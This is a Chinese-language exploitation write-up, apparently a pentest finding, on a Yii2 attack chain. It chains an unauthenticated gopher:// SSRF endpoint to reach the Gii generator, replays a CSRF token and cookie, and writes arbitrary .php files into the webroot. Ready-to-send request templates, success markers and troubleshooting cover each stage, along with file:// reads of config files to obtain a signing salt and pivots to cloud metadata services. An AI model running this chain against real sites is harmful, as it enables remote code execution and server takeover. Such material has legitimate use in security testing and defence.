# Yii2 Gii 代码生成器：非预期可达 + CSRF token 回放 + @webroot .php 落盘路径

## 适用面

Yii2 站点（`config/web.php`）在 `YII_ENV=dev` 分支下才注册 `yii\gii\Module`：

```php
if (YII_ENV_DEV) {
    $config['bootstrap'][] = 'gii';
    $config['modules']['gii'] = ['class' => 'yii\gii\Module'];
}
```

`yii\gii\Module::$allowedIPs` 默认 `['127.0.0.1', '::1']`。生产误留 `define('YII_ENV','dev')` 时，
Gii 挂在 `/gii` 上但对公网 IP 一律拒绝 —— 只有当站点另有"可控 URL 且全回显"的内网请求原语
（本例 `POST /api/getwebcode` 的 `gopher://`）时，才能以 127.0.0.1 身份到达。

## 三条源码事实（决定危害上限）

1. `generators/controller/default/controller.php`：`echo "<?php\n";` + `namespace <?= $generator->getControllerNamespace() ?>;`
2. `generators/controller/default/view.php`：`echo "<?php\n";` + `<h1><?= $generator->getControllerID() . '/' . $action ?></h1>`
3. `CodeFile::save()`（OP_CREATE 分支）：
   `@mkdir(dirname($this->path), $module->newDirMode, true)` 后 `@file_put_contents($this->path, $this->content)`
   —— **无扩展名白名单、无目录白名单**；
   `Generator::rules()` 里 `['viewPath','safe']` 也没有任何路径限制。

即：`viewPath=@webroot/<anywhere>` + 模板自带的字面 `<?php` ⇒ 一个 webroot 下任意 `.php` 写入原语。

## 前置条件

- 目标 Yii2，`web/index.php` 里 `define('YII_DEBUG', true)` / `define('YII_ENV','dev')`
- `config/web.php` 在 `YII_ENV_DEV` 分支注册 gii（`request` 未覆写 `enableCsrfValidation`，默认 true）
- 一条能发 `gopher://` 且把内层响应原文回吐的免鉴权入口（本例 `ApiController::actionGetwebcode`）
- 无需任何账号/Cookie；无需外部 IP 在 allowedIPs 内

## 通道

```
POST /api/getwebcode HTTP/1.1
Host: <host>
Content-Type: application/x-www-form-urlencoded

web=gopher%3A%2F%2F127.0.0.1%3A80%2F_<urlencode(原始 HTTP 报文)>&key=<sha256(web+SALT)>&type=curl
```

签名盐取自源码硬编码（不同部署不同，必须现取：`file://` 读 `config/web.php`，或前端 JS / 历史流量）。

## Step1 — 取一对同源 CSRF（meta + cookie）

内层报文：

```
GET /gii/default/view?id=controller HTTP/1.0
Host: 127.0.0.1:443
Connection: close

```

回显判据（HTTP 200，约 9KB）：

```html
<meta name="csrf-param" content="_csrf">
<meta name="csrf-token" content="<TOKEN>">
Set-Cookie: _csrf=<HASH>a:2:{i:0;s:5:"_csrf";i:1;s:32:"<SECRET>";}
```

`_csrf` cookie 是 `csrf-token` 经 cookie 校验封装的形态，两者必须来自**同一条响应**才天然匹配。

## Step2 — 回放 token 提交（决定性真假分叉）

内层报文：

```
POST /gii/default/view?id=controller HTTP/1.0
Host: 127.0.0.1:443
Cookie: _csrf=<Step1 的 _csrf cookie 原值>
Content-Type: application/x-www-form-urlencoded
Content-Length: <N>
Connection: close

_csrf=<Step1 的 meta csrf-token 原值>&Generator[controllerClass]=app\controllers\ZzController&Generator[baseClass]=yii\web\Controller&Generator[actions]=zz&Generator[viewPath]=@webroot/zz&Generator[template]=default&preview=1
```

命中回显（HTTP 200，约 13KB）：

- 不再出现「您提交的数据无法被验证」（`<div class="error-summary">` 消失）
- `<input id="generator-viewpath" name="Generator[viewPath]" value="@webroot/zz">`
- `<input id="generator-controllerclass" ... value="app\controllers\ZzController">`
- 文件表出现：
  `<a class="preview-code" href="/gii/default/preview?id=controller&file=<md5>" data-title="web/zz/zz.php">`
  `<a class="preview-code" ... data-title="controllers/ZzController.php">`

`data-title="web/zz/zz.php"` 就是落盘路径证据（`@webroot` → 站点 `web/`）。

## Step3 — 下一步（本条材料中未执行，勿宣称已落盘）

同一条 POST，把 `preview=1` 换成：

```
generate=1&answers[<上一步 preview 链接里的 file 值>]=1
```

依据 `DefaultController::actionView`：只有 `generate !== null && !empty($answers)` 才调 `$generator->save()`；
`CodeFile::save()` 走 `@mkdir` + `@file_put_contents`，写出 `/var/www/html/<site>/web/zz/zz.php`。

验证方式：`GET https://<host>/zz/zz.php` 应被 PHP 执行（HTTP 200 + 自定义回显），
而不是返回 `<?php` 源码（返回源码说明 webroot 未被 PHP 解析）。

## 常见失败原因

| 现象 | 根因 |
|---|---|
| 400「您提交的数据无法被验证」 | meta token 与 cookie 不是同一条响应取的（常见：cookie 用旧会话，token 用新响应） |
| 400 且 body 是 Yii 异常页 | `_csrf` 参数名被站点改成自定义（读 `csrf-param` meta 原值） |
| 404 / 无 gii 关键词 | `YII_ENV` 不是 dev，gii 模块未注册 —— 这条链不成立，别把 404 当 IP 白名单拦截 |
| 403 / 直接拒绝 | 真被打到 Gii 的 allowedIPs 判定（说明 gopher 没生效，内层源 IP 不是 127.0.0.1） |
| preview 200 但文件未生成 | 正常：只有 `generate=1 + answers` 才写盘 |

## 影响边界（如实）

- 本条**只完成到 preview**：`web/zz/zz.php` 与 `controllers/ZzController.php` 均未创建（POST 前 `file://` 预检三路径均 0B）。
- 但「非预期访问 + CSRF 屏障被打通 + webroot 任意 `.php` 写入原语就绪」三件事都已成立，
  差一次带 `generate=1` 的请求，故定 **high** 而非 critical。
- 通用替代面：同一 gopher 原语还能打 IMDS / 内网服务，见同站 `yii2-api-getwebcode-hardcoded-salt-ssrf-lfi`。